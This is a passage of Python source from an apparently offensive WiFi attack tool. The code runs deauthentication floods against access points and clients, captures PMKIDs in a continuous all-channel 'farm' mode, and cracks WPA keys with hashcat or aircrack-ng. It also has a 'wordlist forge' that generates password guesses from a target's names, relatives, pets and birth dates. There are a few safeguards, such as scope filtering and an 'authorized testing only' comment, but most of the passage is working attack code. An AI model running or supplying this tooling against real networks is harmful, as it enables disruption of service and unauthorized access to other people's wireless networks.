             else "all clients (broadcast)" if bcast else client)
    info(f"deauthing {BOLD}{scope}{RESET} on {ap['essid']} "
         f"({bssid}, {channel_detail(ap)})")
    if duration:
        info(f"running for {duration}s — {CYAN}Ctrl-C to stop early{RESET}")
    else:
        info(f"running until {CYAN}Ctrl-C{RESET}")

    bursts = 0
    start = time.time()
    try:
        while True:
            elapsed = time.time() - start
            if duration and elapsed >= duration:
                break
            # Each volley sends 5 bursts (directed to every client on broadcast).
            _blast_deauth(iface, bssid, client, 5, clients)
            bursts += 5
            _opsec_jitter()      # randomize cadence when jitter is enabled
            left = f"{int(duration - elapsed):3d}s left" if duration \
                else f"{int(elapsed):3d}s"
            print(f"\r  {RED}⚡{RESET} deauth bursts sent: {BOLD}{bursts}{RESET}"
                  f"   {DIM}{left}{RESET}   ", end="", flush=True)
    except KeyboardInterrupt:
        pass
    finally:
        print()
    ok(f"stopped — {bursts} deauth bursts sent")


# ─── process teardown ────────────────────────────────────────────────────────
def _stop(proc):
    """Stop a subprocess — and, when it was launched in its own session
    (start_new_session=True), the WHOLE process group with it.

    "Stop" on this panel must mean "stop transmitting." A plain .terminate()
    signals only the direct child, so a grandchild an attack tool spawned
    (reaver → pixiewps, a `timeout`-wrapped wash, mdk4's workers) could linger
    on-air after the operator thinks the attack is dead. Attack procs are
    therefore started as their own group leader; here we signal the whole group
    so nothing it spawned survives. CRUCIAL GUARD: only group-kill a child that
    actually leads its own group (getpgid == pid) — a child that shares the
    panel's group would otherwise take the PANEL down with it, so that case
    falls back to the plain per-process terminate/kill (unchanged behaviour)."""
    if proc.poll() is not None:
        return
    group = False
    try:
        if os.getpgid(proc.pid) == proc.pid:        # it leads its own session
            os.killpg(proc.pid, signal.SIGTERM)
            group = True
    except OSError:
        group = False
    if not group:
        proc.terminate()
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        try:
            if group:
                os.killpg(proc.pid, signal.SIGKILL)
            else:
                proc.kill()
        except OSError:
            try:
                proc.kill()
            except OSError:
                pass


# ─── post-capture: convert / crack / pmkid / browse ──────────────────────────
_CAPLIST_CACHE = {}   # workdir -> (dir_mtime, [caps])


def list_captures(workdir):
    """All .cap/.pcapng files in the output dir, newest first.

    Cached on the directory's mtime: the panel asks for this on every redraw
    (model build + the next-step suggestion), but the two globs + getmtime sort
    only re-run when the directory actually changes, so idle keystrokes cost a
    dict lookup, not disk I/O."""
    try:
        dmtime = os.path.getmtime(workdir)
    except OSError:
        dmtime = None
    cached = _CAPLIST_CACHE.get(workdir)
    if cached and cached[0] == dmtime and dmtime is not None:
        return list(cached[1])
    caps = glob.glob(os.path.join(workdir, "*.cap")) + \
        glob.glob(os.path.join(workdir, "*.pcapng"))
    caps = sorted(caps, key=os.path.getmtime, reverse=True)
    _CAPLIST_CACHE[workdir] = (dmtime, list(caps))
    return caps


def pick_capture(workdir):
    caps = list_captures(workdir)
    if not caps:
        warn("no capture files in the output directory yet")
        return None
    print()
    info("captures:")
    for i, c in enumerate(caps, 1):
        size = os.path.getsize(c) // 1024
        print(f"    {BOLD}{i:>2}{RESET}  {os.path.basename(c):<40} "
              f"{DIM}{size} KB{RESET}")
    return caps[ask_int("select capture", 1, len(caps)) - 1]


def _scope_filter_hc22000(out, state):
    """When an engagement scope is set, drop every hash line in a freshly
    converted .hc22000 whose AP is OUT of scope, so a wide/clientless capture
    that physically swept neighbour networks never gets CRACKED outside the ROE.
    Rewrites `out` in place; returns (kept, dropped). No scope set → no-op.

    Honest about its limit: this filters what we crack, not what the radio
    physically received — the raw .pcapng on disk may still hold neighbour
    frames. The operator is told both the drop count and that caveat."""
    if not (state and (state.get("scope") or [])):
        return None            # no scope → nothing to enforce, leave file as-is
    if not out or not os.path.isfile(out):
        return None            # nothing converted / no such file
    try:
        with open(out, encoding="utf-8", errors="ignore") as fh:
            lines = fh.readlines()
    except OSError:
        return None
    kept, dropped = [], 0
    for ln in lines:
        parts = ln.strip().split("*")
        apmac = parts[3] if len(parts) > 3 else ""
        essid = ""
        if len(parts) > 5:
            try:
                essid = bytes.fromhex(parts[5]).decode("utf-8", "replace")
            except ValueError:
                essid = ""
        if in_scope(state, {"essid": essid, "bssid": apmac}):
            kept.append(ln)
        else:
            dropped += 1
    if dropped:
        try:
            with open(out, "w", encoding="utf-8") as fh:
                fh.writelines(kept)
        except OSError:
            return None
    return (len(kept), dropped)


def convert_to_hc22000(cap_file, tools, state=None):
    """Convert a .cap to hashcat .hc22000; return the output path or None.

    When `state` carries an engagement scope, the converted hashes are filtered
    to in-scope APs only (see _scope_filter_hc22000) — so a wide/clientless
    capture never cracks a neighbour network outside the ROE. Callers that omit
    `state` get the old, unfiltered behaviour unchanged."""
    if not tools["hcxpcapngtool"]:
        warn("hcxpcapngtool not installed (pacman -S hcxtools)")
        return None
    out = os.path.splitext(cap_file)[0] + ".hc22000"
    try:
        res = subprocess.run(["hcxpcapngtool", "-o", out, cap_file],
                             capture_output=True, text=True, timeout=300)
    except subprocess.TimeoutExpired:
        warn("hcxpcapngtool timed out converting that capture (malformed/huge "
             "pcap?) — skipped")
        return None
    if os.path.exists(out) and os.path.getsize(out) > 0:
        filt = _scope_filter_hc22000(out, state)
        if filt and filt[1]:
            warn(f"scope filter: dropped {BOLD}{filt[1]}{RESET} out-of-scope "
                 f"AP hash(es) from the convert — cracking only the "
                 f"{BOLD}{filt[0]}{RESET} in-scope. {GHOST}(The raw capture on "
                 f"disk may still contain neighbour frames.){RESET}")
            if filt[0] == 0:
                warn("nothing in scope left to crack in this capture.")
                return None
        ok(f"converted → {BOLD}{out}{RESET}")
        return out
    warn("no crackable hashes found in that capture "
         "(need a complete handshake or PMKID)")
    lines = (res.stdout or "").strip().splitlines()
    if lines:
        print(f"    {DIM}{lines[-1]}{RESET}")
    return None


def do_convert(state):
    cap = pick_capture(state["workdir"])
    if cap:
        convert_to_hc22000(cap, state["tools"], state)
    ask("press Enter to return to the panel", default="")


def crack_mode_menu(state):
    """Pick what wordlists to crack with. Returns a list of paths, or None."""
    ranked = find_wordlists()
    if not ranked:
        wl = ask("wordlist path", default="/usr/share/wordlists/rockyou.txt")
        return [wl] if wl else None

    quick = crack_set("quick", ranked)
    balanced = crack_set("balanced", ranked)
    full = crack_set("full", ranked)

    def sz(lst):
        return _fmt_size(sum(s for _, s in lst))

    _clear_screen()
    _top()
    _row(f"{NEON_PINK}{BOLD}⚔ CRACK MODE{RESET}",
         f"{GHOST}{len(ranked)} lists found{RESET}")
    _sep()
    _row(f"{NEON_CYAN}q{RESET} Quick",
         f"{GHOST}{len(quick)} lists · {sz(quick)}{RESET}")
    _row(f"{GHOST}    top WPA + rockyou, fastest wins{RESET}")
    _row(f"{NEON_CYAN}b{RESET} Balanced",
         f"{GHOST}{len(balanced)} lists · {sz(balanced)}{RESET}")
    _row(f"{GHOST}    quick tier + strong mid lists{RESET}")
    _row(f"{NEON_CYAN}f{RESET} Full",
         f"{GHOST}{len(full)} lists · {sz(full)}{RESET}")
    _row(f"{GHOST}    EVERY wordlist, best-first{RESET}")
    _row(f"{NEON_CYAN}c{RESET} Choose",
         f"{GHOST}browse & hand-pick{RESET}")
    _sep()
    _row(f"{NEON_CYAN}Enter{RESET} back")
    _bot()
    print(f"\n  {NEON_GREEN}▶ Quick is recommended{RESET} "
          f"{GHOST}— it usually cracks home WiFi in seconds to minutes.{RESET}")
    pick = ask("crack mode", default="q").strip().lower()

    if pick == "q":
        return [p for p, _ in quick]
    if pick == "b":
        return [p for p, _ in balanced]
    if pick == "f":
        warn(f"Full = {sz(full)} across {len(full)} lists — this can run for "
             "hours. Ctrl-C stops any time.")
        if not ask("proceed? [y/N]", default="n").lower().startswith("y"):
            return None
        return [p for p, _ in full]
    if pick == "c":
        chosen = do_wordlists(state)
        if not chosen:
            return None
        return chosen if isinstance(chosen, list) else [chosen]
    return None


def do_crack(state):
    cap = pick_capture(state["workdir"])
    if not cap:
        ask("press Enter to return to the panel", default="")
        return
    chosen = crack_mode_menu(state)
    if not chosen:
        ask("press Enter to return to the panel", default="")
        return
    _run_crack(state, cap, chosen if isinstance(chosen, list) else [chosen])
    ask("press Enter to return to the panel", default="")


def _run_crack(state, cap, wanted):
    """Crack `cap` with the given wordlist paths (decompressing .gz as needed).

    Shared by the Crack menu and the Wordlist Forge so a freshly built list
    can go straight at a capture without round-tripping through the browser.
    """
    wordlists = []
    for wl in wanted:
        if wl.endswith(".gz") and os.path.exists(wl):
            plain = os.path.join(state["workdir"], os.path.basename(wl)[:-3])
            if not os.path.exists(plain):
                info(f"decompressing {os.path.basename(wl)} ...")
            if not _gunzip_to(wl, plain):             # verified: clean + non-empty
                warn(f"decompress failed, skipping: {os.path.basename(wl)}")
                continue
            wl = plain
        if os.path.exists(wl):
            wordlists.append(wl)
        else:
            warn(f"skipping missing: {wl}")
    if not wordlists:
        warn("no usable wordlists selected")
        return
    info(f"cracking with {BOLD}{len(wordlists)}{RESET} wordlist(s) "
         f"({_fmt_size(sum(os.path.getsize(w) for w in wordlists))} total)")

    tools = state["tools"]
    # Prefer hashcat on a converted .hc22000 (it stacks multiple wordlists).
    if tools["hashcat"] and tools["hcxpcapngtool"]:
        hc = convert_to_hc22000(cap, tools, state)
        if hc:
            info(f"engine: {BOLD}{hc_device_desc(state)}{RESET}")
            # Honest ETA for the whole wordlist pass (sum of real line counts ÷ the
            # real benchmark speed). Shown, never enforced — you decide.
            cand = sum(n for n in (_wordlist_lines(w) for w in wordlists) if n)
            if cand:
                spd = hc_speed(state)
                eta = f" · {GHOST}≈{_fmt_eta(cand / spd)}{RESET}" if spd else ""
                info(f"{cand:,} candidate(s){eta} — {CYAN}s=status · q=quit · "
                     f"Ctrl-C to stop{RESET}")
            # --session makes this resumable from Crack Lab (option 11); the shared
            # command adds the GPU thermal-abort safety net.
            subprocess.run(_hc_stage_cmd(hc, list(wordlists), "lancut_crack"))
            got = _hc_show(hc)
            if got:
                ok("cracked:")
                print(got)
                # password is everything after the FIRST ':' — a PSK may itself
                # contain ':', so split once (never truncate the real key).
                key = got.splitlines()[-1].split(":", 1)[-1]
                notify("LANCUT — key cracked", key)
            else:
                warn("not cracked with the selected wordlist(s)")
            return
    if tools["aircrack-ng"]:
        # aircrack-ng takes a comma-separated list of wordlists.
        info("launching aircrack-ng ...")
        subprocess.run(["aircrack-ng", "-w", ",".join(wordlists), cap])
    else:
        warn("no cracking engine available (install hashcat or aircrack-ng)")


def do_pmkid(state):
    """Clientless PMKID capture via hcxdumptool (if installed)."""
    if not state["tools"]["hcxdumptool"]:
        warn("hcxdumptool is not installed — PMKID capture is unavailable.")
        info("install it with:  "
             f"{DIM}sudo pacman -S hcxdumptool hcxtools{RESET}")
        info("PMKID pulls key material straight from an AP with NO client "
             "needed (works on many routers, not all).")
        ask("press Enter to return to the panel", default="")
        return
    # PMKID is "clientless" but NOT injection-free: hcxdumptool associates with
    # the AP (transmits) to solicit the PMKID. A non-injecting card can't, so
    # tell the truth rather than spin for nothing.
    if injection_blocked(state, "PMKID capture"):
        ask("press Enter to return to the panel", default="")
        return
    print(noise_line("5", state))
    if ask("mode: [o]ne pass or [f]arm continuously (sweep all channels)?",
           default="o").strip().lower().startswith("f"):
        _pmkid_farm(state)
        ask("press Enter to return to the panel", default="")
        return
    secs = ask_int("PMKID capture seconds (10-120)", 10, 120, default=45)
    out = run_pmkid(state, secs)
    if out:
        ok(f"saved: {BOLD}{out}{RESET}")
        hc = convert_to_hc22000(out, state["tools"], state)
        if hc:
            notify("LANCUT — PMKID captured", os.path.basename(out))
        # A PMKID that converted is crackable — crack now (auto or on a prompt).
        if hc:
            _offer_crack(state, out)
    else:
        warn("no PMKID data captured")
    ask("press Enter to return to the panel", default="")


def _pmkid_farm(state):
    """Continuous clientless PMKID FARM: sweep every channel in rounds, saving a
    pcapng each round, convert to .hc22000, and (optionally) crack new material as
    it lands — runs until Ctrl-C. The longer it sits, the more APs give up a
    PMKID. Same requirements as a single PMKID pass (hcxdumptool + injecting card);
    callers gate those before entry, and this bails safely if state is incomplete
    (so it never half-runs)."""
    if not state.get("tools", {}).get("hcxdumptool") or not state.get("iface"):
        warn("PMKID farm needs hcxdumptool + a live monitor interface")
        return
    round_s = ask_int("seconds per farm round (20-300)", 20, 300, default=60)
    engine = (state["tools"].get("hashcat") or state["tools"].get("aircrack-ng"))
    crack = bool(engine) and ask(
        "crack new PMKIDs each round as they land? [Y/n]",
        default="y").lower().startswith("y")
    info(f"PMKID FARM — {round_s}s rounds sweeping all channels. "
         f"{CYAN}Ctrl-C to stop.{RESET}")
    rounds = grabbed = 0
    try:
        while True:
            rounds += 1
            info(f"round {rounds} — sweeping …")
            out = run_pmkid(state, round_s)        # no target → -F all channels
            if out:
                grabbed += 1
                hc = convert_to_hc22000(out, state["tools"], state)
                ok(f"round {rounds}: saved {BOLD}{os.path.basename(out)}{RESET}")
                if crack and hc:
                    smart_crack(state, out)
            else:
                info(f"round {rounds}: no PMKID this pass — continuing")
    except KeyboardInterrupt:
        pass
    ok(f"farm stopped — {rounds} round(s), {grabbed} capture(s) with data")


def _hcx_channel(ch, band=None):
    """hcxdumptool 8.x wants a band letter on the channel (a=2.4GHz, b=5GHz,
    c=6GHz). Map a channel to that notation, or None.

    When the REAL band is known (band_of value '2.4'/'5'/'6', or a token), use it
    — this is required for 6 GHz, whose channel numbers (1-233) overlap both 2.4
    and 5 GHz, so a bare number can't tell them apart. With no band, fall back to
    a number guess for 2.4/5 GHz and NEVER guess 6 GHz (exactly how band_of()
    avoids mislabelling a band)."""
    try:
        n = int(ch)
    except (ValueError, TypeError):
        return None
    b = (band or "").lower()
    if b in ("6", "6ghz"):
        return f"{n}c"          # 6 GHz (needs the real band — never guessed)
    if b in ("5", "5ghz", "a"):
        return f"{n}b"
    if b in ("2.4", "24", "2.4ghz", "bg"):
        return f"{n}a"
    if n <= 14:
        return f"{n}a"          # band unknown → 2.4 GHz by number
    return f"{n}b"              # 5 GHz by number (never 6 without a known band)


def run_pmkid(state, secs, target=None):
    """Clientless PMKID capture for `secs` seconds. Returns the file or None.

    hcxdumptool 8.x syntax — the old 6.x `--enable_status` flag was removed, so
    using it makes 8.x reject the run. We capture headless to pcapng (our own
    countdown stands in for the status line). When the target AP's channel is
    known we PIN the radio to it (band-aware) for a far higher PMKID yield than
    hopping; with no target we sweep every frequency the card supports (-F) so
    APs off the default ch 1/6/11 aren't missed."""
    # A 6 GHz target can't be pinned here: _hcx_channel derives the band letter
    # from a bare channel number, which is ambiguous on 6 GHz. Refuse rather than
    # pin the wrong band. (The untargeted interactive PMKID still -F sweeps.)
    if target and six_ghz_blocked(target, "targeted PMKID", state.get("iface")):
        return None
    out = os.path.join(state["workdir"],
                       f"pmkid_{datetime.now():%Y%m%d_%H%M%S}.pcapng")
    cmd = ["hcxdumptool", "-i", state["iface"], "-w", out]
    chan = _hcx_channel(target.get("channel"), band_of(target)) if target else None
    if chan:
        cmd += ["-c", chan]
        info(f"running hcxdumptool {secs}s on channel {chan} "
             f"{GHOST}(pinned to target){RESET} — Ctrl-C to stop ...")
    else:
        cmd += ["-F"]           # all supported frequencies
        info(f"running hcxdumptool {secs}s, sweeping all channels — "
             f"{CYAN}Ctrl-C to stop{RESET} ...")
    # own process group so _stop group-kills hcxdumptool cleanly (it transmits —
    # "stop" must leave nothing radiating).
    rf_audit(state, "pmkid-capture",
             (target or {}).get("bssid"), chan,
             detail=("targeted" if chan else "all-channel sweep"))
    proc = subprocess.Popen(
        cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    try:
        for r in range(secs, 0, -1):
            print(f"\r  {DIM}capturing PMKIDs… {r:3d}s{RESET}  ",
                  end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        print()
        _stop(proc)
    if os.path.exists(out) and os.path.getsize(out) > 0:
        return out
    return None


WORDLIST_DIRS = [
    SUITE_WORDLISTS,                       # the suite's own wordlists/ folder
    "/usr/share/wordlists",
    "/usr/share/seclists/Passwords",
    "/usr/share/seclists/Passwords/WiFi-WPA",
    "/usr/share/seclists",
    "/usr/share/dict",
    "/usr/share/john",
    "/usr/share/hashcat",
    os.path.expanduser("~/wordlists"),
    os.path.expanduser("~/Downloads"),
]
WORDLIST_EXT = (".txt", ".lst", ".dict", ".words", ".gz")


_WPA_FRAC_CACHE = {}        # path → (size, mtime, fraction) — avoid re-sampling


def _wpa_fraction(path, sample=400):
    """Fraction of the first `sample` entries that are WPA-valid (>=8 chars).
    Memoized by (size, mtime): the crack-stage builder scores wordlists on every
    pipeline build, and this is the disk-reading part — sampling a file once per
    change (not per crack) keeps repeated cracks from re-reading every list."""
    if path.endswith(".gz"):
        return None
    try:
        st = os.stat(path)
    except OSError:
        return None
    key = (st.st_size, st.st_mtime)
    hit = _WPA_FRAC_CACHE.get(path)
    if hit and hit[:2] == key:
        return hit[2]
    try:
        good = total = 0
        with open(path, encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                total += 1
                if len(line.rstrip("\n")) >= 8:
                    good += 1
                if total >= sample:
                    break
        frac = good / total if total else None
    except OSError:
        return None
    _WPA_FRAC_CACHE[path] = (st.st_size, st.st_mtime, frac)
    return frac


def _wordlist_score(path, size):
    """Rank a wordlist for WPA cracking — higher = try sooner."""
    name = os.path.basename(path).lower()
    full = path.lower()
    score = 0.0
    # Strong positives: purpose-built for WiFi / well-known password lists.
    if any(k in name for k in ("wpa", "wifi", "handshake", "wps", "router")):
        score += 1000
    if name == "rockyou.txt":
        score += 1100                    # the canonical full list — top pick
    elif "rockyou" in name and re.search(r"rockyou-?\d", name):
        score += 300                     # truncated samples: keep, but lower
    elif "rockyou" in name:
        score += 800
    if any(k in name for k in ("probable", "top", "common", "best", "most",
                               "10k", "million", "100000", "darkweb")):
        score += 400
    if any(k in name for k in ("password", "passwd", "pass", "cred", "leaked")):
        score += 250
    # Negatives: these aren't passphrase lists.
    if any(k in full for k in ("username", "/users", "-users", "/dns",
                               "subdomain", "/discovery", "web-content",
                               "directory", "fuzz", "payload", "/sql", "xss",
                               "/api", "web-shells", "/fuzzing")):
        score -= 1200
    if any(k in name for k in ("dutch", "french", "german", "spanish",
                               "italian", "portuguese", "language")):
        score -= 150
    # Count-prefixed lists ("123 password") crack poorly as-is.
    if "withcount" in name or "-count" in name:
        score -= 600
    # WPA length suitability (cheap content sample).
    frac = _wpa_fraction(path)
    if frac is not None:
        score += (frac - 0.5) * 300     # mostly >=8 chars -> boost
    # Mild tie-break: within a tier, smaller lists finish faster.
    score -= min(size, 5_000_000_000) / 5_000_000_000 * 40
    return score


_WORDLIST_CACHE = None


def _wlcache_load():
    """Seed the in-memory sampling/line-count caches from the persisted file once,
    so the first crack of a session doesn't re-read unchanged lists. Each entry is
    revalidated by (size, mtime) at use, so a stale/edited file is simply recounted
    — the cache can only ever skip identical work, never return a wrong number."""
    global _WLCACHE_LOADED
    if _WLCACHE_LOADED:
        return
    _WLCACHE_LOADED = True
    try:
        with open(WLCACHE_PATH, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return
    if not isinstance(data, dict):
        return
    for p, ent in (data.get("wpa") or {}).items():
        if isinstance(ent, list) and len(ent) == 3:
            _WPA_FRAC_CACHE[p] = (ent[0], ent[1], ent[2])
    for p, ent in (data.get("lines") or {}).items():
        if isinstance(ent, list) and len(ent) == 3:
            _WL_LINES_CACHE[p] = (ent[0], ent[1], ent[2])


def _wlcache_save():
    """Persist the sampling/line-count caches (best-effort, never fatal)."""
    try:
        os.makedirs(os.path.dirname(WLCACHE_PATH), exist_ok=True)
        data = {"wpa": {p: list(v) for p, v in _WPA_FRAC_CACHE.items()},
                "lines": {p: list(v) for p, v in _WL_LINES_CACHE.items()}}
        with open(WLCACHE_PATH, "w", encoding="utf-8") as fh:
            json.dump(data, fh)
        user = os.environ.get("SUDO_USER")
        if user and shutil.which("chown"):
            run(["chown", f"{user}:{user}", WLCACHE_PATH])
    except OSError:
        pass


def find_wordlists(refresh=False):
    """Scan common locations. Returns [(path, size)] ranked best-first for WPA.
    Cached per session (walking dirs + content-sampling every list is slow and it's
    called from several crack paths); pass refresh=True to rescan after adding one.
    Sampling results persist across sessions (WLCACHE_PATH), so repeat launches are
    fast; a live 'scanning…' line shows the first (slow) walk isn't a freeze."""
    global _WORDLIST_CACHE
    if _WORDLIST_CACHE is not None and not refresh:
        return _WORDLIST_CACHE
    _wlcache_load()
    if _TTY:
        print(f"\r  {GHOST}scanning wordlists…{RESET}", end="", flush=True)
    found = {}
    for d in WORDLIST_DIRS:
        if not os.path.isdir(d):
            continue
        for root, _dirs, files in os.walk(d):
            for f in files:
                low = f.lower()
                if low.endswith(WORDLIST_EXT) or "rockyou" in low:
                    p = os.path.join(root, f)
                    try:
                        found[p] = os.path.getsize(p)
                    except OSError:
                        pass
    # Best WPA candidate first, size as a secondary tie-break.
    _WORDLIST_CACHE = sorted(found.items(),
                             key=lambda kv: (_wordlist_score(*kv), kv[1]),
                             reverse=True)
    _wlcache_save()                        # remember samples for next session
    if _TTY:
        print("\r" + " " * 24 + "\r", end="", flush=True)   # clear the status line
    return _WORDLIST_CACHE


def _fmt_size(n):
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024
    return f"{n:.1f}GB"


def crack_set(mode, ranked=None):
    """Return an ordered list of (path, size) for a crack mode.

    quick    - top WPA/rockyou tier, bounded for speed
    balanced - quick tier plus the strongest mid-size lists
    full     - every wordlist, best-first
    """
    ranked = ranked if ranked is not None else find_wordlists()
    if mode == "full":
        return list(ranked)
    scored = [(p, s, _wordlist_score(p, s)) for p, s in ranked]
    if mode == "quick":
        # Only the proven fast winners: positive score, cap count + size.
        picked, budget = [], 400 * 1024 * 1024
        for p, s, sc in scored:
            if sc <= 0 or len(picked) >= 12:
                break
            picked.append((p, s))
            budget -= s
            if budget <= 0:
                break
        return picked or [(p, s) for p, s, _ in scored[:5]]
    # balanced
    picked, budget = [], 3 * 1024 * 1024 * 1024
    for p, s, sc in scored:
        if sc <= -200 or len(picked) >= 60:
            break
        picked.append((p, s))
        budget -= s
        if budget <= 0:
            break
    return picked


def do_wordlists(state):
    wls = find_wordlists(refresh=True)      # rescan — you may have just added one
    print()
    if not wls:
        warn("no wordlists found in the usual locations")
        info("searched: " + ", ".join(d for d in WORDLIST_DIRS
                                      if os.path.isdir(d)) or "(none exist)")
        info("get one with:  "
             f"{DIM}sudo pacman -S wordlists  # or seclists{RESET}")
        ask("press Enter to return to the panel", default="")
        return None

    paths = [p for p, _ in wls]
    total = sum(s for _, s in wls)
    # Optional filter so huge lists stay browsable.
    flt = ask(f"filter by name (Enter = show all {len(wls)})",
              default="").strip().lower()
    if flt:
        wls = [(p, s) for p, s in wls if flt in os.path.basename(p).lower()]
        paths = [p for p, _ in wls]
        if not wls:
            warn(f"no wordlists matching '{flt}'")
            ask("press Enter to return to the panel", default="")
            return None

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}WORDLISTS{RESET}  "
          f"{GHOST}({len(wls)} shown · {_fmt_size(total)} total · "
          f"{NEON_GREEN}ranked best-first for WPA{GHOST}){RESET}\n")
    print(f"    {BOLD}{'#':>3}  {'SIZE':>8}  WORDLIST{RESET}")
    for i, (p, size) in enumerate(wls, 1):
        gz = f" {NEON_YELLOW}[gz]{RESET}" if p.endswith(".gz") else ""
        print(f"    {NEON_CYAN}{i:>3}{RESET}  {GHOST}{_fmt_size(size):>8}{RESET}"
              f"  {NEON_PURPLE}{os.path.basename(p)}{RESET}{gz}  "
              f"{GHOST}{os.path.dirname(p)}{RESET}")

    print(f"\n  {GHOST}select: {RESET}{NEON_CYAN}#{RESET}{GHOST} one · "
          f"{RESET}{NEON_CYAN}1,3,5{RESET}{GHOST} several · "
          f"{RESET}{NEON_CYAN}1-9{RESET}{GHOST} range · "
          f"{RESET}{NEON_GREEN}a{RESET}{GHOST} ALL · "
          f"{RESET}Enter back{GHOST}{RESET}")
    pick = ask("select", default="").strip().lower()
    chosen = _parse_selection(pick, paths)
    if not chosen:
        ask("press Enter to return to the panel", default="")
        return None
    if len(chosen) == 1:
        ok(f"selected: {BOLD}{chosen[0]}{RESET}")
    else:
        ok(f"selected {BOLD}{len(chosen)}{RESET} wordlists "
           f"({_fmt_size(sum(os.path.getsize(c) for c in chosen))})")
    ask("press Enter to return to the panel", default="")
    return chosen if len(chosen) > 1 else chosen[0]


def _parse_selection(pick, paths):
    """Turn '#', '1,3', '1-9', or 'a' into a list of selected paths."""
    if not pick:
        return []
    if pick in ("a", "all", "*"):
        return list(paths)
    idxs = set()
    for part in pick.replace(" ", "").split(","):
        if "-" in part:
            try:
                lo, hi = part.split("-")
                idxs.update(range(int(lo), int(hi) + 1))
            except ValueError:
                continue
        elif part.isdigit():
            idxs.add(int(part))
    return [paths[i - 1] for i in sorted(idxs) if 1 <= i <= len(paths)]


# ─── wordlist forge: profile-driven candidate generator ──────────────────────
# Builds a *targeted* WPA passphrase list from what you know about a target —
# the "personal wordlist" idea behind CUPP and elpscrk (the Mr. Robot scene).
# People routinely bake their own name, a partner/kid/pet name, a birth year
# and a "!"/"123" into a router passphrase; this permutes those knowns into a
# short, high-hit-rate list instead of brute-forcing millions of randoms.
#
# Authorized testing only: use on networks/people you own or are explicitly
# permitted to assess.

# leet substitutions people actually use (ordered: most common first)
LEET_MAP = {
    "a": ["@", "4"], "b": ["8"], "e": ["3"], "g": ["9"], "i": ["1", "!"],
    "l": ["1"], "o": ["0"], "s": ["$", "5"], "t": ["7"], "z": ["2"],
}
# short numeric tails people append to a base word, most common first
NUM_TAILS = ["1", "2", "12", "123", "1234", "01", "11", "21", "69", "007",
             "00", "99", "77", "88", "13", "420", "1234567"]
# symbol / mixed tails, most common first
SYM_TAILS = ["!", "1!", "123!", "@", "#", "$", ".", "_", "*", "?", "!!", "@123"]
# separators used when joining two profile words
SEPARATORS = ["", ".", "_", "-", "@"]


def _case_variants(w):
    """Title / lower / UPPER forms of a word, ordered by how common they are."""
    w = w.strip()
    if not w:
        return []
    out = []
    for f in (w.capitalize(), w.lower(), w.upper()):
        if f and f not in out:
            out.append(f)
    return out


def _leet_variants(word, max_variants=48):
    """Bounded leetspeak permutations, natural (partial) forms first.

    A word with many leetable letters would explode if every one were
    substituted at once, so we cap how many *positions* get substituted and
    emit the fewest-substitution forms first — `Ald3rson`/`Alders0n` before
    the full `41d3r50n`, since people rarely leet every character.
    """
    leetable = [i for i, ch in enumerate(word) if ch.lower() in LEET_MAP]
    if not leetable:
        return []
    # Prefer substituting letters with a single, common replacement first;
    # keep adding positions only while the product stays bounded.
    ordered = sorted(leetable, key=lambda i: len(LEET_MAP[word[i].lower()]))
    active, product = [], 1
    for i in ordered:
        n = len(LEET_MAP[word[i].lower()]) + 1          # +1 = keep original
        if active and product * n > max_variants:
            continue
        product *= n
        active.append(i)
    active = set(active)
    choices = [[ch] + LEET_MAP[ch.lower()] if i in active else [ch]
               for i, ch in enumerate(word)]
    out = []
    for combo in itertools.product(*choices):
        s = "".join(combo)
        if s not in out:
            out.append(s)
    # fewest substitutions first = closest to the real word
    out.sort(key=lambda s: sum(c1 != c2 for c1, c2 in zip(s, word)))
    return [s for s in out if s.lower() != word.lower()]


def _digit_tokens(raw_years, raw_dates, raw_numbers, auto_year_range):
    """Expand the numeric profile fields into every digit form people use."""
    toks = []

    def put(x):
        if x and x not in toks:
            toks.append(x)

    for y in raw_years:
        y = re.sub(r"\D", "", y)
        if not y:
            continue
        put(y)
        if len(y) == 4:
            put(y[2:])                          # 1994 -> 94
    for d in raw_dates:
        d = re.sub(r"\D", "", d)
        if not d:
            continue
        put(d)
        if len(d) >= 4:
            put(d[:4])                          # DDMMYYYY -> DDMM
            put(d[2:4] + d[0:2])                # DDMM     -> MMDD
        if len(d) == 8:
            put(d[4:])                          # -> YYYY
            put(d[6:])                          # -> YY
            put(d[:6])                          # -> DDMMYY
    for n in raw_numbers:
        put(re.sub(r"\D", "", n))
    if auto_year_range:
        for y in range(auto_year_range[0], auto_year_range[1] + 1):
            put(str(y))
    return toks


def forge_wordlist(words, digits, opts):
    """Generate an ordered, bounded candidate list from profile tokens.

    Candidates come out best-first — the patterns real people pick most often
    (Name, Name+year, Name+symbol) lead, deeper mutations (leet, two-word
    combos, prefixes, reversals) trail. Feeding them to the cracker in this
    order means the likely passphrases are tried first.
    """
    cap = opts["cap"]
    lo, hi = opts["minlen"], opts["maxlen"]
    seen, out = set(), []

    def add(w):
        if lo <= len(w) <= hi and w not in seen:
            seen.add(w)
            out.append(w)
        return len(out) < cap

    bases = []
    for w in words:
        for f in _case_variants(w):
            if f not in bases:
                bases.append(f)

    num_pool = list(dict.fromkeys(list(digits) + NUM_TAILS)) \
        if opts["suffixes"] else []
    sym_pool = SYM_TAILS if opts["suffixes"] else []
    core_digits = list(digits) or NUM_TAILS[:4]

    # Tier 0 — the bare word (Elliot, elliot, ELLIOT).
    for b in bases:
        if not add(b):
            return out
    # Tier 1 — word + a number (Elliot1994, Elliot123).
    for b in bases:
        for n in num_pool:
            if not add(b + n):
                return out
    # Tier 2 — word + symbol, and word + number + symbol (Elliot!, Elliot1994!).
    for b in bases:
        for s in sym_pool:
            if not add(b + s):
                return out
        for n in core_digits:
            for s in sym_pool:
                if not add(b + n + s):
                    return out
    # Tier 3 — two profile words joined, with separators and tails.
    if opts["combine"]:
        combos = []
        for a in words:
            for b in words:
                if a.lower() == b.lower():
                    continue
                for sep in SEPARATORS:
                    combos.append(a.capitalize() + sep + b.capitalize())
                    combos.append((a + sep + b).lower())
        for c in dict.fromkeys(combos):
            if not add(c):
                return out
